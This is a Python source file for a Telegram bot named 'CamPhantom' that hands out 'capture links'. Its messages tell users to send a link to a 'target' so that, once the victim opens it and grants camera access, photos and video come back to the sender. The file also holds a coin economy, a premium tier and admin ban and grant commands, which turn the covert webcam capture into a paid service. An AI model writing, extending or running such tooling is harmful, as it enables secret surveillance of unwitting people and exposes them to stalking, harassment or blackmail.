"""Telegram bot: link generation, link list, stats, coins, daily bonus, premium tiers, admin commands."""
import html
import logging

from aiogram import Bot, Dispatcher, Router
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import CallbackQuery, InlineKeyboardButton, InlineKeyboardMarkup, Message

import config
import db

logging.basicConfig(level=logging.INFO, format="%(asctime)s [bot] %(levelname)s %(message)s")
log = logging.getLogger("camphantom.bot")

bot = Bot(token=config.BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher(storage=MemoryStorage())
router = Router()
dp.include_router(router)

# admin panel router is attached after the user router so commands still work in FSM states
import panel  # noqa: E402
dp.include_router(panel.router)


def _is_admin(tg_id: int) -> bool:
    try:
        return int(tg_id) in config.ADMIN_IDS
    except (TypeError, ValueError):
        return False


def _url(code: str) -> str:
    return f"{config.PUBLIC_URL}/c/{code}"


def _esc(s) -> str:
    return html.escape(str(s or ""))


def main_kb(tg_id: int) -> InlineKeyboardMarkup:
    rows = [
        [InlineKeyboardButton(text="🔗 Create link", callback_data="newlink")],
        [InlineKeyboardButton(text="📋 My links", callback_data="mylinks"),
         InlineKeyboardButton(text="📊 Stats", callback_data="stats")],
        [InlineKeyboardButton(text="🎁 Daily bonus", callback_data="bonus"),
         InlineKeyboardButton(text="💰 Coins", callback_data="coins")],
        [InlineKeyboardButton(text="⚡ Premium", callback_data="premium")],
    ]
    if _is_admin(tg_id):
        rows.append([InlineKeyboardButton(text="🛠 Admin panel", callback_data="p:home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


BANNED_TEXT = "🚫 Your account is banned. Contact the admin."


# ---------------- core actions ----------------

async def _do_new_link(message: Message, user):
    db.upsert_user(user.id, user.username, user.first_name)
    if db.is_banned(user.id):
        await message.answer(BANNED_TEXT)
        return

    premium = db.is_premium(user.id)
    paid = 0
    if not premium:
        quota = db.get_int_setting("free_links_per_day")
        used = db.count_links_today(user.id)
        if used >= quota:
            cost = max(0, db.get_int_setting("link_cost"))
            if cost:
                if not db.spend_coins(user.id, cost):
                    bal = db.get_coins(user.id)
                    await message.answer(
                        f"🎯 You've used your <b>{quota}</b> free links for today.\n\n"
                        f"💰 Your coins: <b>{bal}</b> — an extra link costs <b>{cost}</b> coins.\n\n"
                        "• Tap <b>🎁 Daily bonus</b> to claim free coins\n"
                        "• Or tap <b>⚡ Premium</b> for unlimited links"
                    )
                    return
                paid = cost

    code = db.create_link(str(user.id))
    url = _url(code)
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🧪 Open (test)", url=url)],
    ])
    extra = ""
    if paid:
        extra = f"\n💰 −{paid} coins · balance: <b>{db.get_coins(user.id)}</b>"
    await message.answer(
        "🔗 <b>Link created</b>\n\n"
        f"<code>{url}</code>\n\n"
        "Send this to your target. The photo and video land back in this chat."
        + extra,
        reply_markup=kb,
        disable_web_page_preview=True,
    )


async def _show_links(message: Message, tg_id: int):
    rows = db.list_links(str(tg_id))
    if not rows:
        await message.answer("You have no links yet. Send /newlink to create one.")
        return
    lines = ["<b>Your links</b>\n"]
    for r in rows:
        status = "🟢" if r["enabled"] else "🔴"
        d = r.get("delay")
        d_txt = f" · ⏱ {d}s" if d is not None else ""
        lines.append(
            f"{status} <code>{_url(r['code'])}</code>\n"
            f"   👁 {r['visits']} visits · 📸 {r['captures']} captures{d_txt}"
        )
    await message.answer("\n".join(lines), disable_web_page_preview=True)


async def _show_stats(message: Message, tg_id: int):
    rows = db.list_links(str(tg_id))
    visits = sum(r["visits"] for r in rows)
    captures = sum(r["captures"] for r in rows)
    u = db.get_user(tg_id)
    tier = "⚡ Premium" if (u and u.get("premium")) or _is_admin(tg_id) else "Free"
    coins = db.get_coins(tg_id)
    await message.answer(
        "📊 <b>Your stats</b>\n\n"
        f"Tier: <b>{tier}</b>\n"
        f"💰 Coins: <b>{coins}</b>\n"
        f"Links: <b>{len(rows)}</b>\n"
        f"Visits: <b>{visits}</b>\n"
        f"Captures: <b>{captures}</b>"
    )


async def _claim_bonus(message: Message, user):
    db.upsert_user(user.id, user.username, user.first_name)
    if db.is_banned(user.id):
        await message.answer(BANNED_TEXT)
        return
    amount = db.get_int_setting("daily_bonus")
    if db.is_premium(user.id):
        amount *= 2
    ok, bal = db.claim_bonus(user.id, amount)
    if ok:
        await message.answer(
            f"🎁 <b>Daily bonus claimed!</b>\n\n+<b>{amount}</b> coins\n"
            f"💰 Balance: <b>{bal}</b>\n\nCome back tomorrow for more."
        )
    else:
        await message.answer(
            f"🎁 You already claimed today's bonus.\n\n💰 Balance: <b>{bal}</b>\n"
            "Come back tomorrow — or invite friends / go Premium for more."
        )


async def _show_coins(message: Message, tg_id: int):
    bal = db.get_coins(tg_id)
    bonus = db.get_int_setting("daily_bonus")
    cost = db.get_int_setting("link_cost")
    await message.answer(
        "💰 <b>Your coins</b>\n\n"
        f"Balance: <b>{bal}</b>\n\n"
        f"• 🎁 Daily bonus: <b>+{bonus}</b> coins (Premium: 2×)\n"
        f"• 🔗 Extra link after the free daily quota: <b>{cost}</b> coins\n"
        "• ⚡ Premium: unlimited links, no coin cost"
    )
    await message.answer("Tap 🎁 Daily bonus below to claim today's coins.", reply_markup=main_kb(tg_id))


# ---------------- user commands ----------------

@router.message(CommandStart())
async def cmd_start(m: Message, state: FSMContext):
    await state.clear()
    db.upsert_user(m.from_user.id, m.from_user.username, m.from_user.first_name)
    if db.is_banned(m.from_user.id):
        await m.answer(BANNED_TEXT)
        return
    await m.answer(
        "👁 <b>CamPhantom</b>\n\n"
        "I generate one-shot capture links. Send a link to your target — when they open it "
        "and allow camera access, the snapshot and video come straight back here.\n\n"
        "Tap <b>Create link</b> to get started.",
        reply_markup=main_kb(m.from_user.id),
    )


@router.message(Command("newlink"))
async def cmd_newlink(m: Message):
    await _do_new_link(m, m.from_user)


@router.message(Command("mylinks"))
async def cmd_mylinks(m: Message):
    await _show_links(m, m.from_user.id)


@router.message(Command("stats"))
async def cmd_stats(m: Message):
    await _show_stats(m, m.from_user.id)


@router.message(Command("coins"))
async def cmd_coins(m: Message):
    await _show_coins(m, m.from_user.id)


@router.message(Command("bonus"))
async def cmd_bonus(m: Message):
    await _claim_bonus(m, m.from_user)


@router.message(Command("premium"))
async def cmd_premium(m: Message):
    await m.answer(
        "⚡ <b>Premium</b>\n\n"
        "• Unlimited links (no daily quota, no coin cost)\n"
        "• 2× daily bonus coins\n"
        "• Priority capture delivery\n\n"
        "Contact the admin to unlock it."
    )


@router.message(Command("help"))
async def cmd_help(m: Message):
    await m.answer(
        "<b>Commands</b>\n\n"
        "/newlink — create a capture link\n"
        "/mylinks — list your links\n"
        "/stats — your stats\n"
        "/coins — your coin balance\n"
        "/bonus — claim the daily bonus\n"
        "/premium — premium info"
    )


# ---------------- callbacks ----------------

@router.callback_query(lambda c: c.data == "newlink")
async def cb_newlink(c: CallbackQuery):
    await c.answer()
    await _do_new_link(c.message, c.from_user)


@router.callback_query(lambda c: c.data == "mylinks")
async def cb_mylinks(c: CallbackQuery):
    await c.answer()
    await _show_links(c.message, c.from_user.id)


@router.callback_query(lambda c: c.data == "stats")
async def cb_stats(c: CallbackQuery):
    await c.answer()
    await _show_stats(c.message, c.from_user.id)


@router.callback_query(lambda c: c.data == "bonus")
async def cb_bonus(c: CallbackQuery):
    await c.answer()
    await _claim_bonus(c.message, c.from_user)


@router.callback_query(lambda c: c.data == "coins")
async def cb_coins(c: CallbackQuery):
    await c.answer()
    await _show_coins(c.message, c.from_user.id)


@router.callback_query(lambda c: c.data == "premium")
async def cb_premium(c: CallbackQuery):
    await c.answer()
    await c.message.answer(
        "⚡ <b>Premium</b>\n\n"
        "• Unlimited links (no daily quota, no coin cost)\n"
        "• 2× daily bonus coins\n"
        "• Priority capture delivery\n\n"
        "Contact the admin to unlock it."
    )


# ---------------- admin commands ----------------

async def _open_panel(m: Message):
    if not _is_admin(m.from_user.id):
        await m.answer("⛔ Admin only.")
        return
    text, markup = panel.home_view()
    await m.answer(text, reply_markup=markup)


@router.message(Command("admin"))
async def cmd_admin(m: Message):
    await _open_panel(m)


@router.message(Command("panel"))
async def cmd_panel(m: Message):
    await _open_panel(m)


@router.message(Command("grant"))
async def cmd_grant(m: Message):
    if not _is_admin(m.from_user.id):
        return
    parts = (m.text or "").split()
    if len(parts) < 2:
        await m.answer("Usage: /grant &lt;tg_id&gt;")
        return
    db.set_premium(parts[1], 1)
    await m.answer(f"✅ <code>{_esc(parts[1])}</code> is now premium.")


@router.message(Command("revoke"))
async def cmd_revoke(m: Message):
    if not _is_admin(m.from_user.id):
        return
    parts = (m.text or "").split()
    if len(parts) < 2:
        await m.answer("Usage: /revoke &lt;tg_id&gt;")
        return
    db.set_premium(parts[1], 0)
    await m.answer(f"🔻 <code>{_esc(parts[1])}</code> premium revoked.")


@router.message(Command("ban"))
async def cmd_ban(m: Message):
    if not _is_admin(m.from_user.id):
        return
    parts = (m.text or "").split()
    if len(parts) < 2:
        await m.answer("Usage: /ban &lt;tg_id&gt;")
        return
    db.set_banned(parts[1], 1)
    await m.answer(f"🚫 <code>{_esc(parts[1])}</code> banned.")


@router.message(Command("unban"))
async def cmd_unban(m: Message):
    if not _is_admin(m.from_user.id):
        return
    parts = (m.text or "").split()
    if len(parts) < 2:
        await m.answer("Usage: /unban &lt;tg_id&gt;")
        return
    db.set_banned(parts[1], 0)
    await m.answer(f"✅ <code>{_esc(parts[1])}</code> unbanned.")


@router.message(Command("coinsadd"))
async def cmd_coinsadd(m: Message):
    if not _is_admin(m.from_user.id):
        return
    parts = (m.text or "").split()
    if len(parts) < 3:
        await m.answer("Usage: /coinsadd &lt;tg_id&gt; &lt;amount&gt; (negative removes)")
        return
    try:
        delta = int(parts[2])
    except ValueError:
        await m.answer("Amount must be an integer.")
        return
    bal = db.add_coins(parts[1], delta)
    await m.answer(f"💰 <code>{_esc(parts[1])}</code> balance: <b>{bal}</b>")


@router.message(Command("usercount"))
async def cmd_usercount(m: Message):
    if not _is_admin(m.from_user.id):
        return
    s = db.stats()
    await m.answer(
        f"👥 Users: <b>{s['users']}</b> · ⚡ premium: {s['premium']} · 🚫 banned: {s['banned']}\n"
        f"🔗 Links: <b>{s['links']}</b>\n"
        f"👁 Visits: <b>{s['visits']}</b>\n"
        f"📸 Captures: <b>{s['captures']}</b>"
    )
